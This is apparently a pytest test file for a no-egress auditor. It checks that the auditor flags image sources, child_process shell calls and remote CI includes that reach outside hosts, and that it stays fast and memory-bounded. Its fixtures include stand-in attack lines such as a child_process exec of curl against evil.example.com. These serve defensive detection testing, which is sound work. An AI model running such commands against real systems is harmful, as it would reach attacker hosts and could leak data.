"""A script that binds many names to created elements or to `child_process` is read in time in proportion to it, with
the reading the one pattern of all its names gives, case folded as `re.IGNORECASE` folds it; a pipeline key that
carries a YAML anchor, a tag, or both, and nothing else, is read as the same key with nothing after its colon; the
PowerShell alias reading keeps one byte for each place of the line and compiles no pattern of the whole line."""
import random
import re
import subprocess
import sys
from pathlib import Path

import pytest

import entrovouch.no_egress_auditor as nea
from entrovouch.no_egress_auditor import audit
from _speed import SLOW

SRC = "declared-remote-source"
URL = "external-url"
CALL = "unresolved-call"
EVIL = "https://evil.example.com/x"
ROOT = str(Path(nea.__file__).resolve().parent.parent)


def _kinds(tmp_path, files):
    for name, text in files.items():
        p = tmp_path / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(text.encode("utf-8"))
    return sorted({(f["line"] if isinstance(f, dict) else f.line, f["kind"] if isinstance(f, dict) else f.kind)
                   for f in audit(tmp_path).findings})


# --- the readings give what the one pattern of every name gives ------------------------------------------------------

SETS = r"""\s*\.\s*(?:src\s*=(?!=)|setAttribute\s*\(\s*['"`]src['"`]\s*,)"""
CREATION = r"""(?:createElement\s*\(\s*['"`]\w+['"`]\s*\)|new\s+Image(?:\s*\(\s*\))?)(?:\s*\)+)?""" + SETS


def _one_pattern_created(names):
    on_name = r"(?<![\w$.])(?:" + "|".join(re.escape(n) for n in sorted(names)) + r")" + SETS
    return re.compile(on_name + "|" + CREATION, re.IGNORECASE)


def _one_pattern_process(names):
    return re.compile(r"(?:\b(?:" + "|".join(sorted(re.escape(a) for a in names)) + r")\s*\.\s*|(?<![.\w$]))"
                      r"(?:exec|execSync|execFile|execFileSync|spawn|spawnSync|fork)\s*\(")


# name letters where IGNORECASE and `str.lower` / `str.casefold` part: the Kelvin sign, the long s, the dotted capital I,
# the dotless i, the sigmas, sharp s, a titlecase digraph, the two iota-dialytika-tonos, Greek iota and the
# prosgegrammeni, Cyrillic ve and its rounded form, a superscript, an Arabic-Indic digit, a CJK character
LETTERS = list("aAiIkKsSx_") + ["\u212a", "\u017f", "\u0130", "\u0131", "\u03c2", "\u03c3", "\u03a3", "\xdf", "\u1e9e",
                                "\u01c5", "\u0390", "\u1fd3", "\u03b9", "\u1fbe", "\u0432", "\u1c80", "\xb2", "\u0663",
                                "\u4e2d"]
# characters that are not name characters, among them the combining ypogegrammeni, which a Greek iota matches
OTHER = ["\u0345", " ", "\xa0", "\t", ".", "(", ")", "=", "'", ";", "$", "\u3000"]
CREATED_WORDS = [".src", ".src =", ". src=", ".SRC =", ".src==", ".setAttribute('src',", "new Image().src = ",
                 "createElement('img').src=", "NEW image().Src = ", "CreateElement('IMG').SRC=", "x", "a.b"]
PROCESS_WORDS = [".exec(", ".execSync (", ". spawn(", ".fork(", "exec(", "fork (", "child_process", ".exe(", "x", "a.b"]


def _name(rng):
    return rng.choice(LETTERS) + "".join(rng.choice(LETTERS + list("01$")) for _ in range(rng.randint(0, 4)))


def _spelled(rng, name):
    """The name as written in a line: some letters in the other case or another of their class, or a near miss."""
    out = "".join(rng.choice([c, c.upper()[:1], c.lower()[:1], {"k": "\u212a", "s": "\u017f", "i": "\u0131",
                                                               "\u03b9": "\u0345", "\u03c3": "\u03c2"}.get(c, c)])
                  for c in name)
    return rng.choice([out, out, out, out[:-1], out + "1", "$" + out, "x" + out])


def _line(rng, names, words):
    return "".join(_spelled(rng, rng.choice(names)) if rng.random() < 0.35 else
                   rng.choice(words) if rng.random() < 0.6 else rng.choice(OTHER + LETTERS)
                   for _ in range(rng.randint(0, 12)))


def _span(m):
    return None if m is None else (m.span(), m.groups())


def test_a_created_elements_src_is_found_where_the_one_pattern_of_its_names_finds_it():
    rng = random.Random("2026112880-created")
    matched = 0
    for _ in range(400):
        names = sorted({_name(rng) for _ in range(rng.choice([1, 2, 3, 8, 30]))})
        src = "\n".join(f"var {n} = new Image();" for n in names)
        made, one = nea._created_element_src_re(src), _one_pattern_created(names)
        for _ in range(25):
            line = _line(rng, names, CREATED_WORDS)
            want = [_span(m) for m in one.finditer(line)]
            assert [_span(m) for m in made.finditer(line)] == want, (names, line)
            assert _span(made.search(line)) == _span(one.search(line)), (names, line)
            matched += bool(want)
    assert matched > 1000


def test_a_process_call_is_found_where_the_one_pattern_of_its_names_finds_it():
    rng = random.Random("2026112881-process")
    found = 0
    for _ in range(400):
        names = {_name(rng) for _ in range(rng.choice([1, 2, 3, 8, 30]))} | {"child_process"}
        calls, one = nea._JsProcessCalls(names), _one_pattern_process(names)
        for _ in range(25):
            line = _line(rng, sorted(names), PROCESS_WORDS)
            want = one.search(line) is not None
            assert bool(calls.search(line)) == want, (sorted(names), line)
            found += want
    assert found > 1000


@pytest.mark.parametrize("files,expected", [
    # a name read with IGNORECASE's folding: the Kelvin sign and `k`, the long s and `s`, the dotted capital I and `i`
    ({"a.js": "var \u212aimg = new Image();\nkIMG.src = '" + EVIL + "';\n"}, [(2, URL), (2, CALL)]),
    ({"a.js": "var \u017frc0 = new Image();\nSRC0.src = '" + EVIL + "';\n"}, [(2, URL), (2, CALL)]),
    ({"a.js": "var \u0130mg = new Image();\nimg.src = '" + EVIL + "';\n"}, [(2, URL), (2, CALL)]),
    # a name the file does not bind, and one it binds only after a dot (`x.img`)
    ({"a.js": "var img = new Image();\nimgs.src = '" + EVIL + "';\nx.img.src = '" + EVIL + "';\n"},
     [(2, URL), (3, URL)]),
    # a data address loads nothing from elsewhere
    ({"a.js": "var img = new Image();\nimg.src = 'data:image/png;base64,AAAA';\n"}, []),
    # child_process bound to a name, and the call on it; a call on another name is not one
    ({"a.js": "const cp = require('child_process');\ncp.exec('curl " + EVIL + "');\n"},
     [(1, "subprocess-shell"), (2, URL), (2, "subprocess-shell")]),
    ({"a.js": "const cp = require('child_process');\nx$cp.exec('curl');\nacp.exec('curl');\n"},
     [(1, "subprocess-shell"), (2, "subprocess-shell")]),
])
def test_the_readings_turn_on_these_forms(tmp_path, files, expected):
    assert _kinds(tmp_path, files) == expected


CHILD = r'''
import sys, time
sys.path.insert(0, sys.argv[1])
import entrovouch.no_egress_auditor as m
name, n = sys.argv[2], int(sys.argv[3])
t = time.perf_counter()
if name == "created":
    lines = [f"var a{k} = new Image();" for k in range(n)] + ["a1.src = 'https://evil.example.com/x';"]
    made = m._created_element_src_re("\n".join(lines))
    found = sum(1 for ln in lines if made.search(ln))
elif name == "process":
    text = "".join(f"const c{k} = require('child_process');\n" for k in range(n)) + "c1.exec('curl x');\n"
    found = sum(f.kind == "subprocess-shell" for f in m._js_expression_findings(text, m._strip_js_comments(text), "a.js"))
print(found, time.perf_counter() - t)
'''


@pytest.mark.parametrize("name,found,limit", [("created", 1, 3), ("process", 1, 10)])
def test_a_script_of_many_names_is_read_in_a_few_seconds(name, found, limit):
    # 57,000 names, one a line, about 2 MB: each line is searched once, not once for each name (the created
    # reading alone, under 3 s; the whole expression reading of the script, under 10 s)
    try:
        r = subprocess.run([sys.executable, "-c", CHILD, ROOT, name, "57000"], capture_output=True, text=True, timeout=90)
    except subprocess.TimeoutExpired:
        pytest.fail(f"57,000 {name} names did not finish in 90 s")
    assert r.returncode == 0, r.stderr
    got, seconds = r.stdout.split()
    assert int(got) == found and float(seconds) < limit * SLOW, r.stdout


# --- a key that carries a YAML anchor, a tag or both is the same key ---------------------------------------------------

GH = "on: push\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: a/b@v1\n"
PROPERTIES = ["!!map", "!!seq", "!custom", "!<tag:yaml.org,2002:map>", "!", "&a !!map", "!!map &a", "!!map  # note"]


@pytest.mark.parametrize("props", PROPERTIES)
@pytest.mark.parametrize("make,expected", [
    # an input named `uses` or `image` under `with:` (or under `env:`) is a value; the step's own `uses:` is read
    (lambda p: {".github/workflows/ci.yml": GH + f"        with: {p}\n          uses: evil/x@v1\n          image: alpine:3\n"},
     [(6, SRC)]),
    (lambda p: {".github/workflows/ci.yml": GH + f"        env: {p}\n          uses: evil/x@v1\n"}, [(6, SRC)]),
    # a CI variable named `include` is a variable: its address is an address
    (lambda p: {".gitlab-ci.yml": f"variables: {p}\n  include: '{EVIL}'\n  image: alpine:3\n"}, [(2, URL)]),
    # the entries under `include:` are includes, the `name:` under `image:` and the entries under `services:` images
    (lambda p: {".gitlab-ci.yml": f"include: {p}\n  - remote: {EVIL}\n"}, [(2, SRC)]),
    (lambda p: {".gitlab-ci.yml": f"build:\n  image: {p}\n    name: alpine:3.19\n  script: [echo]\n"}, [(3, SRC)]),
    (lambda p: {".gitlab-ci.yml": f"build:\n  services: {p}\n    - postgres:16\n  script: [echo]\n"}, [(3, SRC)]),
], ids=["with", "env", "variables", "include", "image", "services"])
def test_a_key_that_carries_a_tag_is_read_as_the_same_key(tmp_path, make, expected, props):
    assert _kinds(tmp_path, make(props)) == expected
    assert _kinds(tmp_path / "crlf", {k: v.replace("\n", "\r\n") for k, v in make(props).items()}) == expected


@pytest.mark.parametrize("files,expected", [
    # the same keys with nothing after the colon, and with an anchor alone
    ({".github/workflows/ci.yml": GH + "        with:\n          uses: evil/x@v1\n"}, [(6, SRC)]),
    ({".github/workflows/ci.yml": GH + "        with: &w\n          uses: evil/x@v1\n"}, [(6, SRC)]),
    ({".gitlab-ci.yml": "build:\n  image: &i\n    name: alpine:3.19\n  script: [echo]\n"}, [(3, SRC)]),
    # a tag or an anchor before a value on the same line is not a key alone: the value is read as before
    ({".gitlab-ci.yml": "build:\n  image: !!str alpine:3.19\n  script: [echo]\n"}, [(2, SRC)]),
    ({".gitlab-ci.yml": "build:\n  image: &i alpine:3.19\n  script: [echo]\n"}, [(2, SRC)]),
    ({".gitlab-ci.yml": f"include: !!str {EVIL}\n"}, [(1, SRC)]),
    # an include entry's key that carries an anchor or a tag, its value on the next line: what it carries is read
    # as its value, and an unquoted address on the next line is an address
    ({".gitlab-ci.yml": f"include:\n  - remote: !!str\n      {EVIL}\n"}, [(2, SRC), (3, URL)]),
    ({".gitlab-ci.yml": f"include:\n  - remote: &r !!str\n      '{EVIL}'\n"}, [(2, SRC)]),
    ({".gitlab-ci.yml": "include:\n  - template: !!str\n      Auto-DevOps.gitlab-ci.yml\n"}, [(2, SRC)]),
    ({".gitlab-ci.yml": "include:\n  - component: &c\n      gitlab.com/g/p/c@1.0\n"}, [(2, SRC)]),
    ({".gitlab-ci.yml": "include:\n  - local: !!str\n      ci/x.yml\n"}, []),
    # a `uses:` that carries an anchor or a tag, its reference on the next line, is not read; with nothing, it is
    ({".github/workflows/ci.yml": GH.replace("a/b@v1", "!!str") + "          evil/x@v1\n"}, []),
    ({".github/workflows/ci.yml": GH.replace("a/b@v1", "&u") + "          evil/x@v1\n"}, []),
    ({".github/workflows/ci.yml": GH.replace(" a/b@v1", "") + "          evil/x@v1\n"}, [(7, SRC)]),
])
def test_the_neighbours_of_a_key_that_carries_a_tag_are_read_as_before(tmp_path, files, expected):
    assert _kinds(tmp_path, files) == expected


# --- the PowerShell alias reading ---------------------------------------------------------------------------------------

def test_no_pattern_of_a_whole_alias_line_is_compiled():
    # the one pattern of an alias line splits options that may end at the next one every way before it gives up a
    # line, so the module reads the line in parts and compiles no such pattern
    assert not hasattr(nea, "_PS_ALIAS_RE")
    tail = r"(?:-\w+(?::\S+|\s+\S+)?\s*)*$"
    assert not [k for k, v in vars(nea).items() if isinstance(v, re.Pattern) and tail in v.pattern]


MEMORY_CHILD = r'''
import sys, time, tracemalloc
sys.path.insert(0, sys.argv[1])
import entrovouch.no_egress_auditor as m
line = "Set-Alias a b" + " " * (1 << 20) + "x"
tracemalloc.start()
r = m._ps_alias(line)
print(r, tracemalloc.get_traced_memory()[1])
'''


def test_a_one_megabyte_alias_line_is_read_in_a_few_megabytes():
    r = subprocess.run([sys.executable, "-c", MEMORY_CHILD, ROOT], capture_output=True, text=True, timeout=120)
    assert r.returncode == 0, r.stderr
    result, peak = r.stdout.split()
    assert result == "None" and int(peak) < 8 << 20, r.stdout
